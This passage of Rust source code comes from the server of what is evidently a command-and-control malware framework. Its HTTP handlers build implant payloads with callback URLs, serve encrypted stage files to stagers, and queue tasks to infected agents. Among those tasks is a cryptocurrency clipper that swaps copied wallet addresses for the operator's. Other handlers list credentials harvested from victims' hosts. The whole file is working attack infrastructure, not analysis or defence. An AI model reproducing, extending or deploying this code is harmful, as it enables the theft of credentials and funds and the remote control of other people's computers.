            Json(ApiError { error: "output_format must be 'exe', 'dll', or 'bat'".to_string() }),
        ).into_response();
    }
    // Reject control characters in user-supplied strings that get interpolated into C source
    if body.user_agent.chars().any(|c| c.is_control()) {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "user_agent contains invalid characters".to_string() }),
        ).into_response();
    }
    for url in &body.callback_urls {
        if url.chars().any(|c| c.is_control()) {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: "callback URL contains invalid characters".to_string() }),
            ).into_response();
        }
        if !url.starts_with("http://") && !url.starts_with("https://") {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: "callback URL must start with http:// or https://".to_string() }),
            ).into_response();
        }
    }

    let config_json = serde_json::to_string(&body).unwrap_or_default();

    // Acquire build semaphore — only 1 build at a time to avoid CPU thrashing
    let _permit = match state.build_semaphore.try_acquire() {
        Ok(permit) => permit,
        Err(_) => {
            return (
                StatusCode::TOO_MANY_REQUESTS,
                Json(ApiError { error: "A build is already in progress. Please wait for it to finish.".to_string() }),
            ).into_response();
        }
    };

    let result = crate::builder::build_agent(
        &body,
        &state.server_keypair,
        &state.config.agent_source_dir,
        &state.config.payloads_dir,
        &state.config.gcc_path,
    )
    .await;

    match result {
        Ok(build_result) => {
            let record = queries::PayloadRecord {
                payload_id: build_result.payload_id.clone(),
                name: body.name.clone(),
                config_json,
                file_path: build_result.file_path.to_string_lossy().to_string(),
                file_size: build_result.file_size as i64,
                agent_pubkey: build_result.agent_pubkey_hex.clone(),
                built_by: operator.clone(),
                built_at: chrono::Utc::now().to_rfc3339(),
                status: "ready".to_string(),
            };

            if let Err(e) = queries::insert_payload(&state.db, &record).await {
                error!("Failed to insert payload record: {}", e);
                return (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    Json(ApiError { error: "failed to save payload record".to_string() }),
                ).into_response();
            }

            state.event_bus.emit(Event::new(
                "payload_build",
                "",
                &operator,
                &format!("Payload '{}' built successfully", body.name),
                "success",
            ));

            info!(payload_id = %record.payload_id, name = %body.name, "Payload built");

            (StatusCode::CREATED, Json(record)).into_response()
        }
        Err(e) => {
            // Log the full error (may contain GCC output) server-side only.
            error!("Payload build failed: {}", e);
            // Return a generic message to the client to avoid leaking internal
            // build toolchain details (compiler paths, flags, source paths).
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "payload build failed".to_string() }),
            ).into_response()
        }
    }
}

// ============================================================================
// GET /api/payloads
// ============================================================================

pub async fn list_payloads(
    State(state): State<Arc<AppState>>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    match queries::get_payloads(&state.db).await {
        Ok(payloads) => {
            if claims.role == "admin" {
                Json(payloads).into_response()
            } else {
                let filtered: Vec<_> = payloads
                    .into_iter()
                    .filter(|p| p.built_by == claims.sub)
                    .collect();
                Json(filtered).into_response()
            }
        }
        Err(e) => {
            error!("Failed to fetch payloads: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "database error".to_string() }),
            ).into_response()
        }
    }
}

// ============================================================================
// GET /api/payloads/:id/download
// ============================================================================

pub async fn download_payload(
    State(state): State<Arc<AppState>>,
    Path(payload_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    let record = match queries::get_payload(&state.db, &payload_id).await {
        Ok(Some(r)) => r,
        Ok(None) => {
            return (
                StatusCode::NOT_FOUND,
                Json(ApiError { error: "payload not found".to_string() }),
            ).into_response();
        }
        Err(e) => {
            error!("Failed to fetch payload: {}", e);
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "database error".to_string() }),
            ).into_response();
        }
    };

    // Ownership check: operators can only download their own payloads
    if claims.role != "admin" && record.built_by != claims.sub {
        return StatusCode::FORBIDDEN.into_response();
    }

    let file_path = std::path::Path::new(&record.file_path);

    // Prevent path traversal: file must be inside the payloads directory.
    // Both canonicalize() calls must succeed — if either fails (e.g. file
    // doesn't exist or payloads dir was removed), reject the request rather
    // than comparing empty/default paths which could bypass the check.
    let payloads_dir = &state.config.payloads_dir;
    let canonical_path = match file_path.canonicalize() {
        Ok(p) => p,
        Err(_) => {
            return (
                StatusCode::NOT_FOUND,
                Json(ApiError { error: "payload file not found".to_string() }),
            ).into_response();
        }
    };
    let canonical_payloads = match payloads_dir.canonicalize() {
        Ok(p) => p,
        Err(_) => {
            error!("Payloads directory {:?} does not exist or is inaccessible", payloads_dir);
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "payloads directory unavailable".to_string() }),
            ).into_response();
        }
    };
    if !canonical_path.starts_with(&canonical_payloads) {
        error!("Payload path {:?} is outside payloads directory, refusing to serve", file_path);
        return (
            StatusCode::FORBIDDEN,
            Json(ApiError { error: "payload path is outside allowed directory".to_string() }),
        ).into_response();
    }

    match tokio::fs::read(file_path).await {
        Ok(data) => {
            let safe_name: String = record.name.chars()
                .filter(|c| c.is_alphanumeric() || *c == '-' || *c == '_' || *c == '.')
                .collect();
            let ext = if record.file_path.ends_with(".bat") { "bat" } else { "exe" };
            let filename = format!("{}.{}", if safe_name.is_empty() { "payload" } else { &safe_name }, ext);
            (
                StatusCode::OK,
                [
                    (header::CONTENT_TYPE, "application/octet-stream".to_string()),
                    (
                        header::CONTENT_DISPOSITION,
                        format!("attachment; filename=\"{}\"", filename),
                    ),
                ],
                data,
            ).into_response()
        }
        Err(e) => {
            error!("Failed to read payload file: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "failed to read payload file".to_string() }),
            ).into_response()
        }
    }
}

// ============================================================================
// DELETE /api/payloads/:id
// ============================================================================

pub async fn delete_payload(
    State(state): State<Arc<AppState>>,
    Path(payload_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    let record = match queries::get_payload(&state.db, &payload_id).await {
        Ok(Some(r)) => r,
        Ok(None) => {
            return (
                StatusCode::NOT_FOUND,
                Json(ApiError { error: "payload not found".to_string() }),
            ).into_response();
        }
        Err(e) => {
            error!("Failed to fetch payload: {}", e);
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "database error".to_string() }),
            ).into_response();
        }
    };

    // Ownership check: operators can only delete their own payloads
    if claims.role != "admin" && record.built_by != claims.sub {
        return StatusCode::FORBIDDEN.into_response();
    }

    // Delete the payload directory (contains the binary)
    let file_path = std::path::Path::new(&record.file_path);
    if let Some(parent) = file_path.parent() {
        let payloads_dir = &state.config.payloads_dir;
        // Canonicalize both paths to prevent traversal via symlinks or ".."
        match (parent.canonicalize(), payloads_dir.canonicalize()) {
            (Ok(canon_parent), Ok(canon_payloads)) if canon_parent.starts_with(&canon_payloads) => {
                let _ = tokio::fs::remove_dir_all(&canon_parent).await;
            }
            (Ok(canon_parent), Ok(_)) => {
                error!("Payload path {:?} is outside payloads directory, refusing to delete", canon_parent);
            }
            _ => {
                error!("Cannot canonicalize payload path {:?} or payloads dir, refusing to delete", parent);
            }
        }
    }

    if let Err(e) = queries::delete_payload(&state.db, &payload_id).await {
        error!("Failed to delete payload record: {}", e);
        return (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ApiError { error: "failed to delete payload".to_string() }),
        ).into_response();
    }

    info!(payload_id = %payload_id, "Payload deleted");
    StatusCode::NO_CONTENT.into_response()
}

// ============================================================================
// GET /api/agents/:id/chat
// ============================================================================

pub async fn get_chat(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    match queries::get_chat_messages(&state.db, &agent_id).await {
        Ok(messages) => Json(messages).into_response(),
        Err(e) => {
            error!("Failed to fetch chat messages: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "database error".to_string() }),
            )
                .into_response()
        }
    }
}

// ============================================================================
// POST /api/agents/:id/chat
// ============================================================================

#[derive(Debug, Deserialize)]
pub struct ChatRequest {
    pub message: String,
}

pub async fn send_chat(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    let operator = claims.sub.clone();

    let body: ChatRequest = match axum::Json::from_request(req, &state).await {
        Ok(axum::Json(b)) => b,
        Err(e) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError {
                    error: format!("invalid request: {}", e),
                }),
            )
                .into_response();
        }
    };

    if body.message.trim().is_empty() {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError {
                error: "message cannot be empty".to_string(),
            }),
        )
            .into_response();
    }

    // Check agent exists
    if state.agents.get_agent_info(&agent_id).is_none() {
        return (
            StatusCode::NOT_FOUND,
            Json(ApiError {
                error: "agent not found".to_string(),
            }),
        )
            .into_response();
    }

    // Create a task with command="chat"
    let task = Task {
        task_id: uuid::Uuid::new_v4().to_string(),
        command: "chat".to_string(),
        args: vec![body.message],
        data: vec![],
        timeout: 300, // 5 min timeout for user response
    };

    if let Err(e) = queries::insert_task(&state.db, &agent_id, &task, &operator).await {
        error!("Failed to persist chat task: {}", e);
        return (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ApiError {
                error: "failed to store chat message".to_string(),
            }),
        )
            .into_response();
    }

    crate::tasks::enqueue_task(&state.agents, &state.event_bus, &agent_id, task.clone(), &operator);

    info!(agent_id = %agent_id, task_id = %task.task_id, "Chat message sent");

    (
        StatusCode::CREATED,
        Json(serde_json::json!({ "task_id": task.task_id })),
    )
        .into_response()
}

// ============================================================================
// POST /api/agents/:id/clipper
// ============================================================================

#[derive(Debug, Deserialize)]
pub struct ClipperRequest {
    pub action: String,              // "start" | "stop" | "config"
    #[serde(default)]
    pub wallets: Option<serde_json::Value>, // { "btc": "addr", "eth": "addr", ... }
}

pub async fn clipper_action(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    let operator = claims.sub.clone();

    let body: ClipperRequest = match axum::Json::from_request(req, &state).await {
        Ok(axum::Json(b)) => b,
        Err(e) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: format!("invalid request: {}", e) }),
            ).into_response();
        }
    };

    if state.agents.get_agent_info(&agent_id).is_none() {
        return (
            StatusCode::NOT_FOUND,
            Json(ApiError { error: "agent not found".to_string() }),
        ).into_response();
    }

    let mut task_ids = Vec::new();

    // If action is "start" and wallets are provided, send config first
    if body.action == "start" {
        if let Some(ref wallets) = body.wallets {
            let config_json = serde_json::to_string(wallets).unwrap_or_default();
            let config_task = Task {
                task_id: uuid::Uuid::new_v4().to_string(),
                command: "clipper_config".to_string(),
                args: vec![config_json],
                data: vec![],
                timeout: 30,
            };
            if let Err(e) = queries::insert_task(&state.db, &agent_id, &config_task, &operator).await {
                error!("Failed to persist clipper config task: {}", e);
                return (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    Json(ApiError { error: "failed to store task".to_string() }),
                ).into_response();
            }
            crate::tasks::enqueue_task(&state.agents, &state.event_bus, &agent_id, config_task.clone(), &operator);
            task_ids.push(config_task.task_id);
        }
    }

    // Map action to command
    let command = match body.action.as_str() {
        "start" => "clipper_start",
        "stop" => "clipper_stop",
        "config" => {
            let config_json = body.wallets
                .as_ref()
                .map(|w| serde_json::to_string(w).unwrap_or_default())
                .unwrap_or_default();
            let task = Task {
                task_id: uuid::Uuid::new_v4().to_string(),
                command: "clipper_config".to_string(),
                args: vec![config_json],
                data: vec![],
                timeout: 30,
            };
            if let Err(e) = queries::insert_task(&state.db, &agent_id, &task, &operator).await {
                error!("Failed to persist clipper config task: {}", e);
                return (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    Json(ApiError { error: "failed to store task".to_string() }),
                ).into_response();
            }
            crate::tasks::enqueue_task(&state.agents, &state.event_bus, &agent_id, task.clone(), &operator);
            info!(agent_id = %agent_id, "Clipper config task queued");
            return (
                StatusCode::CREATED,
                Json(serde_json::json!({ "task_id": task.task_id })),
            ).into_response();
        }
        _ => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: "action must be 'start', 'stop', or 'config'".to_string() }),
            ).into_response();
        }
    };

    let task = Task {
        task_id: uuid::Uuid::new_v4().to_string(),
        command: command.to_string(),
        args: vec![],
        data: vec![],
        timeout: 30,
    };

    if let Err(e) = queries::insert_task(&state.db, &agent_id, &task, &operator).await {
        error!("Failed to persist clipper task: {}", e);
        return (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ApiError { error: "failed to store task".to_string() }),
        ).into_response();
    }

    crate::tasks::enqueue_task(&state.agents, &state.event_bus, &agent_id, task.clone(), &operator);
    task_ids.push(task.task_id.clone());

    info!(agent_id = %agent_id, action = %body.action, "Clipper action queued");

    (
        StatusCode::CREATED,
        Json(serde_json::json!({ "task_id": task.task_id, "all_task_ids": task_ids })),
    ).into_response()
}

// ============================================================================
// GET /api/server-info
// ============================================================================

pub async fn server_info(
    State(state): State<Arc<AppState>>,
) -> impl IntoResponse {
    let cfg = &state.config;
    // Extract port from listener_bind (e.g. "0.0.0.0:8443" → "8443")
    let listener_port = cfg.listener_bind
        .rsplit(':')
        .next()
        .unwrap_or("8443");
    let default_callback = format!("https://{}:{}", cfg.listener_host, listener_port);

    Json(serde_json::json!({
        "listener_host": cfg.listener_host,
        "listener_port": listener_port,
        "default_callback_url": default_callback,
    }))
}

// ============================================================================
// GET /api/payloads/:id/stage — serve encrypted payload for stager download
// ============================================================================

pub async fn stage_payload(
    State(state): State<Arc<AppState>>,
    Path(payload_id): Path<String>,
) -> impl IntoResponse {
    let record = match queries::get_payload(&state.db, &payload_id).await {
        Ok(Some(r)) => r,
        _ => return StatusCode::NOT_FOUND.into_response(),
    };

    // Look for encrypted .bin file alongside the .exe
    let exe_path = std::path::Path::new(&record.file_path);
    let enc_path = exe_path.with_extension("bin");

    // Path traversal check
    let payloads_dir = &state.config.payloads_dir;
    let canonical_enc = match enc_path.canonicalize() {
        Ok(p) => p,
        Err(_) => return StatusCode::NOT_FOUND.into_response(),
    };
    let canonical_payloads = match payloads_dir.canonicalize() {
        Ok(p) => p,
        Err(_) => return StatusCode::NOT_FOUND.into_response(),
    };
    if !canonical_enc.starts_with(&canonical_payloads) {
        return StatusCode::FORBIDDEN.into_response();
    }

    match tokio::fs::read(&enc_path).await {
        Ok(data) => {
            (
                StatusCode::OK,
                [(header::CONTENT_TYPE, "application/octet-stream".to_string())],
                data,
            ).into_response()
        }
        Err(_) => StatusCode::NOT_FOUND.into_response(),
    }
}

// ============================================================================
// Credentials history
// ============================================================================

#[derive(Debug, Serialize)]
pub struct CredentialGrab {
    pub task_id: String,
    pub agent_id: String,
    pub hostname: String,
    pub username: String,
    pub os_version: String,
    pub output: String,
    pub received_at: String,
}

pub async fn list_credentials(
    State(state): State<Arc<AppState>>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    // Admins see all credentials; operators see only their own agents' grabs
    let operator_filter = if claims.role == "admin" { None } else { Some(claims.sub.as_str()) };
    match queries::get_credential_results(&state.db, operator_filter).await {
        Ok(rows) => {
            let grabs: Vec<CredentialGrab> = rows
                .into_iter()
                .map(|(task_id, agent_id, hostname, username, os_version, output, received_at)| {
                    CredentialGrab {
                        task_id,
                        agent_id,
                        hostname,
                        username,
                        os_version,
                        output,
                        received_at,
                    }
                })
                .collect();
            (StatusCode::OK, Json(grabs)).into_response()
        }
        Err(e) => {
            error!("Failed to fetch credentials: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError {
                    error: "Failed to fetch credentials".into(),
                }),
            )
                .into_response()
        }
    }
}
